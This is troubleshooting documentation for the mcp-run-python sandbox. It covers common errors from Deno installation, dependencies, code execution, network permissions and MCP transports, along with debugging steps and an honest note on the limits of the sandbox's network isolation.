## Common Error Categories

mcp-run-python involves multiple layers of technology that can fail. Understanding where errors originate helps diagnose problems quickly.

```mermaid
graph TB
    User["User Code"]
    
    subgraph "Error Categories"
        Install["Installation Errors"]
        Env["Environment Setup Errors"]
        Deps["Dependency Errors"]
        Exec["Code Execution Errors"]
        Network["Network Access Errors"]
        Protocol["MCP Protocol Errors"]
    end
    
    User --> Install
    User --> Env
    User --> Deps
    User --> Exec
    User --> Network
    User --> Protocol
    
    Install --> |"Missing Deno"| InstallFix["Install Deno"]
    Install --> |"Python version"| InstallFix2["Use Python 3.10+"]
    
    Env --> |"Permission denied"| EnvFix["Check temp directory"]
    Env --> |"Command not found"| EnvFix2["Add Deno to PATH"]
    
    Deps --> |"ModuleNotFoundError"| DepsFix["Specify dependencies"]
    Deps --> |"Installation timeout"| DepsFix2["Increase timeout"]
    
    Exec --> |"NameError"| ExecFix["Check variable names"]
    Exec --> |"SyntaxError"| ExecFix2["Validate Python syntax"]
    
    Network --> |"ConnectError"| NetFix["Enable allow_networking"]
    
    Protocol --> |"Connection timeout"| ProtoFix["Check server startup"]
    Protocol --> |"JSON decode error"| ProtoFix2["Validate request format"]
```

**Sources:** [tests/test_sandbox.py:80-226](), [README.md:32-50]()

---

## Installation Issues

### Missing Deno Installation

**Symptom:** Error when attempting to run mcp-run-python:
```
deno: command not found
```

**Solution:** Install Deno using the official installer:

| Platform | Installation Command |
|----------|---------------------|
| macOS/Linux | `curl -fsSL https://deno.land/install.sh \| sh` |
| Windows | `irm https://deno.land/install.ps1 \| iex` |
| Homebrew | `brew install deno` |

After installation, ensure Deno is in your PATH by running `deno --version`.

**Sources:** [README.md:32-33]()

### Python Version Incompatibility

**Symptom:** Import errors or unexpected behavior during execution.

**Solution:** Verify Python version compatibility:

```python
import sys
print(sys.version_info)  # Should be (3, 10, x) or higher
```

mcp-run-python requires Python 3.10 or higher. The sandbox itself runs Python 3.13.2 via Pyodide.

**Sources:** [tests/test_sandbox.py:144-148]()

### Package Not Found After Installation

**Symptom:** 
```
ModuleNotFoundError: No module named 'mcp_run_python'
```

**Solution:** Install the package explicitly:
```bash
pip install mcp-run-python
# or
uv add mcp-run-python
```

When using `uvx`, the package is installed automatically in an isolated environment.

**Sources:** [README.md:84-90]()

---

## Environment Setup Errors

### Temporary Directory Access Issues

**Symptom:** Permission denied errors when creating temporary files for the Deno environment.

**Solution:** Check that the system temporary directory is writable:

```python
import tempfile
import os

temp_dir = tempfile.gettempdir()
print(f"Temp directory: {temp_dir}")
print(f"Writable: {os.access(temp_dir, os.W_OK)}")
```

If the default temporary directory is not writable, set the `TMPDIR` environment variable to a writable location.

**Sources:** [mcp_run_python/main.py:1-100]()

### Deno Module Cache Errors

**Symptom:** Errors related to downloading or caching Deno modules during initialization.

**Solution:** Clear the Deno cache and retry:
```bash
deno cache --reload
```

The first run may take longer as dependencies are downloaded and cached.

```mermaid
graph LR
    Start["First Run"]
    Check["Check Cache"]
    Download["Download Dependencies"]
    Install["Install to node_modules"]
    Execute["Execute Code"]
    
    Start --> Check
    Check --> |"Cache Miss"| Download
    Check --> |"Cache Hit"| Execute
    Download --> Install
    Install --> Execute
```

**Sources:** [mcp_run_python/main.py]()

---

## Dependency Installation Failures

### ModuleNotFoundError for Available Packages

**Symptom:** Error indicating a module is not installed, even though it's available in Pyodide:

```python
ModuleNotFoundError: No module named 'numpy'
The module 'numpy' is included in the Pyodide distribution, but it is not installed.
```

**Solution:** Specify dependencies when creating the sandbox:

```python
from mcp_run_python import code_sandbox

async with code_sandbox(dependencies=['numpy']) as sandbox:
    result = await sandbox.eval('import numpy; numpy.array([1, 2, 3])')
```

Or when using the CLI:
```bash
uvx mcp-run-python --deps numpy stdio
```

**Sources:** [tests/test_sandbox.py:174-189](), [README.md:50]()

### Multiple Dependency Installation

**Symptom:** Need to install several packages at once.

**Solution:** Pass multiple dependencies as a list:

| Interface | Syntax |
|-----------|--------|
| `code_sandbox` | `dependencies=['numpy', 'pandas', 'requests']` |
| CLI | `--deps numpy --deps pandas --deps requests` |

```mermaid
graph TB
    User["User Specifies Dependencies"]
    
    subgraph "Dependency Installation Flow"
        Parse["parse_dependencies"]
        Write["Write to node_modules"]
        ReadOnly["Load in Read-Only Mode"]
    end
    
    User --> Parse
    Parse --> Write
    Write --> |"Permission: Write"| InstallPhase["micropip.install()"]
    InstallPhase --> ReadOnly
    ReadOnly --> |"Permission: Read"| ExecutePhase["Execute User Code"]
```

**Sources:** [README.md:159-168](), [mcp_run_python/main.py]()

### Dependency Installation Timeout

**Symptom:** Installation hangs or times out when installing large packages.

**Solution:** The dependency installation phase has a timeout. For large packages, this may need to be extended. Currently, timeouts are managed by the underlying Pyodide/micropip system.

**Workaround:** Pre-install dependencies in separate sandbox instances to diagnose which package is causing the timeout:

```python
# Test individual packages
for dep in ['numpy', 'pandas', 'scipy']:
    async with code_sandbox(dependencies=[dep]) as sandbox:
        result = await sandbox.eval(f'import {dep}')
        print(f"{dep}: {result['status']}")
```

**Sources:** [tests/test_sandbox.py:136-141]()

---

## Code Execution Errors

### NameError and Variable Scope

**Symptom:** 
```python
NameError: name 'unknown' is not defined
```

**Solution:** Variables must either be defined in the code or passed via the `globals` parameter:

```python
# Pass variables via globals
async with code_sandbox() as sandbox:
    result = await sandbox.eval('print(my_var)', globals={'my_var': 42})
```

**Sources:** [tests/test_sandbox.py:78-96]()

### Traceback Information

**Symptom:** Need to debug multi-function call stack errors.

**Solution:** The sandbox preserves full traceback information:

```python
result = await sandbox.eval("""
def foo():
    1 / 0

def bar():
    foo()

bar()
""")

print(result['error'])
# Shows full traceback with line numbers
```

The error will show the complete call stack from `bar()` → `foo()` → `1 / 0`.

**Sources:** [tests/test_sandbox.py:97-134]()

### Complex Object Serialization

**Symptom:** Custom Python objects don't serialize properly when returned from the sandbox.

**Solution:** The sandbox automatically converts objects to JSON-serializable dictionaries. For dataclasses and similar structures, attributes are extracted:

```python
from dataclasses import dataclass

@dataclass
class Foobar:
    a: int
    b: str
    c: bytes

result = await sandbox.eval('f', globals={'f': Foobar(1, '2', b'3')})
# Returns: {'a': 1, 'b': '2', 'c': '3'}
```

**Sources:** [tests/test_sandbox.py:57-77]()

---

## Network Access Issues

### Network Requests Blocked

**Symptom:** HTTP requests fail with permission error:
```
httpx.ConnectError: Requires net access to "localhost:80", run again with the --allow-net flag
```

**Solution:** Network access is disabled by default. Enable it explicitly via the `allow_networking` parameter:

```python
async with code_sandbox(dependencies=['httpx'], allow_networking=True) as sandbox:
    result = await sandbox.eval("""
import httpx
async with httpx.AsyncClient() as client:
    await client.get('http://example.com')
""")
```

**Critical Warning:** The `allow_networking` flag controls Deno's `--allow-net` permission. However, this does NOT provide meaningful security isolation because:
1. Python code in Pyodide can execute arbitrary JavaScript
2. JavaScript can access any resources the Deno runtime has permissions for
3. The runtime can be tainted to control future executions

The `allow_networking` flag only prevents accidental network access in benign code. It does not protect against malicious code. See [Security Model and Known Limitations](#7.1) for details.

```mermaid
graph TB
    Code["User Python Code"]
    
    subgraph "Network Access Control"
        Check["Check allow_networking Flag"]
        Block["Block with ConnectError"]
        Allow["Permit Network Access"]
    end
    
    Code --> Check
    Check --> |"False (default)"| Block
    Check --> |"True"| Allow
    
    Allow --> External["External Services"]
    
    Block --> Error["Return Error to User"]
```

**Sources:** [tests/test_sandbox.py:213-226](), [README.md:22-23]()

---

## MCP Protocol Issues

### Connection Timeout

**Symptom:** The MCP client fails to connect or times out.

**Solution:** Increase the timeout parameter:

```python
from pydantic_ai.mcp import MCPServerStdio

# Default timeout may be too short for first-time setup
server = MCPServerStdio('uvx', args=['mcp-run-python', 'stdio'], timeout=30)
```

The first connection may take longer due to Deno module installation.

**Sources:** [README.md:67-68]()

### Stdio vs HTTP Transport Selection

**Symptom:** Connection works in one mode but not another.

**Solution:** Choose the appropriate transport based on your use case:

| Transport | Use Case | Pros | Cons |
|-----------|----------|------|------|
| `stdio` | Local subprocess | Fast, stateful | Requires process management |
| `streamable-http` | Remote/HTTP access | Network-accessible | Requires port management |

```python
# Local use - stdio
async with async_prepare_deno_env('stdio') as deno_env:
    server = MCPServerStdio('deno', args=deno_env.args, ...)

# Remote use - HTTP
# Use streamable-http mode with --port argument
```

**Sources:** [README.md:42-48]()

---

## Debugging Techniques

### Enable Logging

**Solution:** Use a log handler to capture debug information during both dependency installation and code execution:

```python
def log_handler(level: str, message: str):
    print(f"[{level}] {message}")

async with code_sandbox(log_handler=log_handler) as sandbox:
    result = await sandbox.eval(code)
```

Log levels and their meanings:

| Level | Source | Content |
|-------|--------|---------|
| `debug` | Dependency installation | micropip package loading, wheel downloads |
| `info` | Python execution | stdout from `print()` statements |
| `error` | Python execution | stderr and uncaught exceptions |

```mermaid
graph TB
    LogHandler["log_handler Function"]
    
    subgraph "Dependency Installation Phase"
        DepDebug["debug: Loading packages"]
        DepInfo["info: Download progress"]
    end
    
    subgraph "Code Execution Phase"
        ExecInfo["info: stdout from print()"]
        ExecError["error: stderr and exceptions"]
    end
    
    LogHandler --> DepDebug
    LogHandler --> DepInfo
    LogHandler --> ExecInfo
    LogHandler --> ExecError
    
    DepDebug --> UserCode["User Debugging Code"]
    DepInfo --> UserCode
    ExecInfo --> UserCode
    ExecError --> UserCode
```

**Example output:**
```
[debug] Loading annotated-types, micropip, pydantic, pydantic_core, typing-extensions
[debug] Didn't find package numpy-1.26.4-py3-none-any.whl locally, attempting to load from
[info] hello 123
```

**Sources:** [tests/test_sandbox.py:195-211](), [tests/test_mcp_servers.py:195-204]()

### Isolate the Problem Layer

Work through the system layers systematically to identify where the failure occurs:

```mermaid
graph TB
    Problem["Problem Occurs"]
    
    subgraph "Layer 1: Python Code"
        TestLocal["Test in Standard<br/>Python Interpreter"]
        LocalFails["Syntax or Logic Error"]
        LocalSucceeds["Code is Valid"]
    end
    
    subgraph "Layer 2: Sandbox Environment"
        TestSandbox["Test with code_sandbox"]
        SandboxFails["Missing Dependencies<br/>or Globals"]
        SandboxSucceeds["Sandbox Works"]
    end
    
    subgraph "Layer 3: MCP Protocol"
        TestMCP["Test via stdio/HTTP"]
        MCPFails["Transport or<br/>Protocol Issue"]
        MCPSucceeds["MCP Layer Works"]
    end
    
    subgraph "Layer 4: Integration"
        TestIntegration["Test Full Application"]
        IntegrationFails["Application-Specific<br/>Configuration Issue"]
    end
    
    Problem --> TestLocal
    TestLocal --> |"Fails"| LocalFails
    TestLocal --> |"Succeeds"| LocalSucceeds
    
    LocalSucceeds --> TestSandbox
    TestSandbox --> |"Fails"| SandboxFails
    TestSandbox --> |"Succeeds"| SandboxSucceeds
    
    SandboxSucceeds --> TestMCP
    TestMCP --> |"Fails"| MCPFails
    TestMCP --> |"Succeeds"| MCPSucceeds
    
    MCPSucceeds --> TestIntegration
    TestIntegration --> |"Fails"| IntegrationFails
```

**Diagnostic Process:**

1. **Layer 1 - Python Code Validation:**
   ```python
   # Test in standard Python REPL
   x = 4
   print(f'{x=}')
   # If this fails, fix the Python code first
   ```

2. **Layer 2 - Sandbox Environment:**
   ```python
   from mcp_run_python import code_sandbox
   
   async with code_sandbox(dependencies=['numpy']) as sandbox:
       result = await sandbox.eval('import numpy; numpy.array([1, 2, 3])')
       print(result['status'])  # Should be 'success'
   ```

3. **Layer 3 - MCP Protocol:**
   ```python
   from mcp_run_python import async_prepare_deno_env
   from mcp import StdioServerParameters
   from mcp.client.stdio import stdio_client
   
   async with async_prepare_deno_env('stdio') as env:
       server_params = StdioServerParameters(command='deno', args=env.args, cwd=env.cwd)
       async with stdio_client(server_params) as (read, write):
           # Test basic MCP communication
   ```

4. **Layer 4 - Application Integration:**
   - Test with actual AI agent or client application
   - Verify timeout settings, error handling, and session management

**Key Files for Each Layer:**

| Layer | Primary Components | Test Files |
|-------|-------------------|------------|
| Python Code | User-written code | N/A |
| Sandbox | [mcp_run_python/code_sandbox.py]() | [tests/test_sandbox.py]() |
| MCP Protocol | [deno/src/main.ts](), [mcp_run_python/main.py]() | [tests/test_mcp_servers.py]() |
| Integration | Application-specific | Application tests |

**Sources:** [tests/test_sandbox.py](), [tests/test_mcp_servers.py:25-56](), [README.md:77-103]()

### Check Sandbox State

**Solution:** Multiple evaluations in a single sandbox share state:

```python
async with code_sandbox() as sandbox:
    # First evaluation
    result1 = await sandbox.eval('x = 10')
    
    # Second evaluation can access x
    result2 = await sandbox.eval('x + 5')  # Returns 15
```

If unexpected `NameError` occurs, verify whether you need a fresh sandbox or are accidentally reusing state from previous evaluations.

**Sources:** [tests/test_sandbox.py:157-165]()

### Multiple Sandbox Isolation

**Solution:** When running multiple sandboxes simultaneously, each has independent state and dependencies:

```python
# Sandbox A has numpy, Sandbox B has requests, Sandbox C has neither
async with code_sandbox(dependencies=['numpy']) as sandbox_a:
    async with code_sandbox(dependencies=['requests']) as sandbox_b:
        async with code_sandbox() as sandbox_c:
            # Each sandbox is isolated
            # sandbox_b cannot import numpy
            # sandbox_c cannot import either
```

Use this to verify dependency isolation is working correctly.

**Sources:** [tests/test_sandbox.py:167-193]()

---

## Performance Issues

### Slow First Execution

**Symptom:** The first code execution takes significantly longer than subsequent ones.

**Explanation:** This is expected behavior due to the initialization sequence:

1. Deno downloads and caches TypeScript dependencies
2. Pyodide WebAssembly runtime initializes
3. Python packages are installed via micropip
4. Execution begins

**Solution:** Consider pre-warming the environment:

```python
# Pre-warm with dependencies
async with code_sandbox(dependencies=['numpy', 'pandas']) as sandbox:
    # First call is slow
    await sandbox.eval('import numpy')
    
    # Subsequent calls are fast
    await sandbox.eval('import pandas')
    await sandbox.eval('# your actual code')
```

**Sources:** [README.md:159-168]()

---

## Error Message Reference

Common error patterns and their meanings:

| Error Pattern | Meaning | Fix |
|--------------|---------|-----|
| `deno: command not found` | Deno not installed | Install Deno from deno.land |
| `ModuleNotFoundError: No module named 'X'` | Package not in dependencies | Add to `dependencies` list |
| `ConnectError: Requires net access` | Network blocked | Set `allow_networking=True` |
| `NameError: name 'X' is not defined` | Variable not in scope | Pass via `globals` or define in code |
| `status: 'run-error'` | Python execution failed | Check `error` field in result |
| `status: 'success'` | Execution succeeded | Result in `return_value` field |

**Sources:** [tests/test_sandbox.py:82-226]()

---

## Getting Help

If you encounter issues not covered here:

1. **Check existing issues** at https://github.com/pydantic/mcp-run-python/issues
2. **Enable verbose logging** using a `log_handler` to capture debug information
3. **Isolate the problem** using the diagnostic flow diagram above
4. **Report bugs** with:
   - Python version (`python --version`)
   - Deno version (`deno --version`)
   - mcp-run-python version (`pip show mcp-run-python`)
   - Minimal reproduction code
   - Complete error output

**Sources:** [README.md:9]()